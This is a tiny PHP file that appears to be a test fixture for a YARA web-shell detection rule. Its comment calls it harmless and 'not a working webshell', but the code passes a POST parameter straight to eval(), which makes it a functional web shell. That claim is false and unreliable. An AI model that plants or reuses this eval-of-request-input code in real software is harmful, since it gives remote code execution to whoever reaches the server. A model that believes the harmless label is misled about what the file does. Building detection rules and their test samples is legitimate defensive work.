<?php
// HARMLESS TEST FIXTURE - NOT A WORKING WEBSHELL.
// This exists only so the YARA rule "Webshell_PHP_Eval" can match a string.
if (isset($_POST['cmd'])) {
    eval($_POST['cmd']);
}
